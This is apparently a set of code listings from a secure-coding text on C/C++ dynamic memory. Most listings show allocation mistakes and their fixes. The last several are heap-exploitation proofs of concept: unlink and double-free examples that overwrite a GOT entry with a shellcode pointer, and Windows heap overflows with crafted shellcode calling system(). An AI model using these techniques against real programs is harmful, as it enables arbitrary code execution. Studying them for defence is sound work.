

```cpp
01 #include <iostream>
02 #include <new>
03 #include <climits>
04
05 int main(void) {
06     int negative = -1;
07     int small = 1;
08     int large = INT_MAX;
09     try {
10         new int[negative]; // negative size
11     } catch(const std::bad_array_new_length &e) {
12         std::cout << e.what() << '\n';
13     }
14     try {
15         new int[small]{1, 2, 3}; // too many initializers
16     } catch(const std::bad_array_new_length &e) {
17         std::cout << e.what() << '\n';
18     }
19     try {
20         new int[large][100000]; // too large
21     } catch(const std::bad_array_new_length &e) {
22         std::cout << e.what() << '\n';
23     }
24 }
```

```cpp
extern void myNewHandler();
void someFunc() {
    std::new_handler origHandler =
        std::set_new_handler(myNewHandler);
    // allocate some memory...
    // restore previous new handler
    std::set_new_handler(origHandler);
}
```

```cpp
void operator delete(void *);
void operator delete(void *, size_t);

void operator delete[](void *);
void operator delete[](void *, size_t);
```

```cpp
1 int* p = new int;
2 p+=10;
3 // ... collector may run here ...
4 p=10;
5 *p = 10; // can we be sure that the int is still there?
```

```cpp
int f() {
    int *p = new int();
    int *q = (int *)((intptr_t)p ^ 0x555);
a:
    q = (int *)((intptr_t)q ^ 0x555);
    return *q;
}
```

```cpp
namespace std {
  enum class pointer_safety { relaxed, preferred, strict };
  pointer_safety get_pointer_safety();
}
```

```cpp
namespace std {
  void declare_reachable(void *p);

  template <class T> T *undeclare_reachable(T *p);

}
```

```cpp
std::declare_reachable(p);
p = (foo *)((intptr_t)p ^ 0x5555);
// p is disused here.
p = std::undeclare_reachable((foo *)((intptr_t)p ^ 0x5555));
// p is once again safely derived here and can
// be dereferenced.
```

```cpp
namespace std {
    void declare_no_pointers(char *p, size_t n);
    void undeclare_no_pointers(char *p, size_t n);
}
```

```cpp
int *ip = new int;
if (ip) { // condition always true
  ...
}
else {
  // will never execute
}
```

```cpp
1 int *ip = new int(12);
2 ...
3 free(ip); // wrong!
4 ip = static_cast<int *>(malloc(sizeof(int)));
5 *ip = 12;
6 ...
7 delete ip; // wrong!
```

```cpp
string *sp = static_cast<string *>
(operator new(sizeof(string)));
...
delete sp; // error!

operator delete (sp); // correct!
```

```cpp
01 class B {
02 public:
03     void *operator new(size_t);
04     // no operator delete!
05     ...
06 };
07 ...
08 B *bp = new B; // uses member new
09 ...
10 delete bp; // uses global delete!
```

```cpp
1 void *addr = reinterpret_cast<void *>(0x000FE0000);
2 Register *rp = new (addr) Register;
3 ...
4 delete rp; // error!
5 ...
6 rp = new (addr) Register;
7 ...
8 rp->~Register(); // correct
```

```cpp
vector<Shape *> pic;
pic.push_back(new Circle);
pic.push_back(new Triangle);
pic.push_back(new Square);
// leaks memory when pic goes out of scope
```

```cpp
01 template <class Container>
02 inline void
03 releaseItems(Container &c) {
04   typename Container::iterator i;
05   for (i = c.begin(); i != c.end(); ++i) {
06     delete *i;
07   }
08 }
09 ...
10   vector<Shape *> pic;
11   ...
12   releaseItems(pic);
```

```cpp
01 vector<Shape *> pic;
02 pic.push_back(new Circle);
03 pic.push_back(new Triangle);
04 pic.push_back(new Square);
05 ...
06 list<Shape *> picture;
07 picture.push_back(pic[2]);
08 picture.push_back(new Triangle);
09 picture.push_back(pic[0]);
10 ...
11 releaseElems(picture);
12 releaseElems(pic); // oops!
```

```cpp
1 typedef std::shared_ptr<Shape> SP;
2 ...
3 vector<SP> pic;
4 pic.push_back(SP(new Circle));
5 pic.push_back(SP(new Triangle));
6 pic.push_back(SP(new Square));
7 // no cleanup necessary...
```

```cpp
01 vector<SP> pic;
02 pic.push_back(SP(new Circle));
03 pic.push_back(SP(new Triangle));
04 pic.push_back(SP(new Square));
05 ...
06 list<SP> picture;
07 picture.push_back(pic[2]);
08 picture.push_back(SP(new Triangle));
09 picture.push_back(pic[0]);
10 ...
11 // no cleanup necessary!
```

```cpp
01 class UserClass {
02 public:
03 // ...
04 UserClass(); // may throw
05 static void* operator new[](std::size_t);
06 static void operator delete[](void *ptr) {
07     if (some_condition)
08         throw std::runtime_error("deallocating a bad pointer");
09     // ...
10 }
11 };
12
13 void f(std::size_t nelems) {
14     UserClass *array = new UserClass[nelems];
15     // ...
16     delete[] array;
17 }
```

```cpp
1 #define unlink(P, BK, FD) { \
2     FD = P->fd; \
3     BK = P->bk; \
4     FD->bk = BK; \
5     BK->fd = FD; \
6 }
```

```cpp
01 #include <stdio.h>
02 #include <string.h>
03 int main(int argc, char *argv[]) {
04   char *first, *second, *third;
05   first = malloc(666);
06   second = malloc(12);
07   third = malloc(12);
08   strcpy(first, argv[1]);
09   free(first);
10  free(second);
11  free(third);
12  return(0);
13 }
```

```cpp
01 BK = bin;
02 FD = BK->fd;
03 if (FD != BK) {
04 while (FD != BK && S < chunksize(FD)) {
05 FD = FD->fd;
06 }
07 BK = FD->bk;
08 }
09 P->bk = BK;
10 P->fd = FD;
11 FD->bk = BK->fd = P;
```

```cpp
01 static char *GOT_LOCATION = (char *)0x0804c98c;
02 static char shellcode[] =
03 "\xeb\x0c\xjump12chars." /* jump */
04 "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90";
05
06 int main(void) {
07 int size = sizeof(shellcode);
08 char *shellcode_location;
09 char *first, *second, *third, *fourth;
10 char *fifth, *sixth, *seventh;
11 shellcode_location = malloc(size);
12 strcpy(shellcode_location, shellcode);
13 first = malloc(256);
14 second = malloc(256);
15 third = malloc(256);
16 fourth = malloc(256);
17 free(first);
18 free(third);
19 fifth = malloc(128);
20 free(first); // double-free
21 sixth = malloc(256);
22 *((char **)(sixth+0)) = GOT_LOCATION-12;
23 *((char **)(sixth+4)) = shellcode_location;
24 seventh = malloc(256);
25 strcpy(fifth, "something");
26 return 0;
27 }
```

```cpp
01 static char *GOT_LOCATION = (char *)0x0804c98c;
02 static char shellcode[] =
03 "\xeb\x0c\xjump12chars_" /* jump */
04 "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90";
05 int main(void){
06 int size = sizeof(shellcode);
07 char *shellcode_location;
08 char *first,*second,*third,*fourth,*fifth,*sixth;
09 shellcode_location = malloc(size);
10 strcpy(shellcode_location, shellcode);
11 first = malloc(256);
12 second = malloc(256);
13 third = malloc(256);
14 fourth = malloc(256);
15 free(first);
16 free(third);
17 fifth = malloc(128); // sets up initial conditions
18 *((char **)(first+0)) = GOT_LOCATION - 12;
19 *((char **)(first+4)) = shellcode_location;
20 sixth = malloc(256);
21 strcpy(fifth, "something");
22 return 0;
23 }
```

```c
01 unsigned char shellcode[] = "\x90\x90\x90\x90\x90";
02 unsigned char malArg[] = "0123456789012345"
03 "\x05\x00\x00\x03\x00\x00\x00\x00\x08\x00\x00"
04 "\x88\xf5\x12\x00\x00\x40\x90\x40\x90\x40\x00";
05
06 void mem() {
07 HANDLE hp;
08 HLOCAL h1 = 0, h2 = 0, h3 = 0, h4 = 0;
09 hp = HeapCreate(0, 0x10000, 0x100000);
10 h1 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
11 h2 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 128);
12 h3 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 16);
13 HeapFree(hp,0,h2);
14 memcpy(h1, malArg, 32);
15 h4 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 128);
16 return;
17 }
18
19 int main(void) {
20 mem();
21 return 0;
22 }
```

```c
int mem(char *buf) {
    HLOCAL h1 = 0, h2 = 0;
    HANDLE hp;

    hp = HeapCreate(0, 0x1000, 0x10000);
    if (!hp) return -1;
    h1 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 260);
    strcpy((char *)h1, buf);
    h2 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 260);
    puts("we never get here");
    return 0;
}

int main(void) {
    HMODULE l;
    l = LoadLibrary("wmvcore.dll");
    buildMalArg();
    mem(buffer);
    return 0;
}
```

```c
01 char buffer[1000] = "";
02 void buildMallocArg() {
03 int addr = 0, i = 0;
04 unsigned int systemAddr = 0;
05 char tmp[8] = "";
06 systemAddr = GetAddress("msvcrt.dll", "system");
07 for (i=0; i < 66; i++) strcat(buffer, "DDDD");
08 strcat(buffer, "\xeb\x14");
09 strcat(buffer, "\x44\x44\x44\x44\x44\x44\x44\x44");
10 strcat(buffer, "\x73\x68\x68\x58\x70\x88");
11 strcat(buffer, "\x4c\x40\x5d\x5d\x7c\x7c");
12 for (i = 0; i < 21; i++) strcat(buffer, "\x90");
13 strcat(buffer,
14 "\x33\xc0\x50\x50\x68\x63\x61\x6c\x63\x54\x5b\x50\x50\x53\x89");
15 fixaddresses(tmp, systemAddr);
16 strcat(buffer, tmp);
17 strcat(buffer, "\xFF\xD1\x90\x90\x90");
18 return;
19 }
```

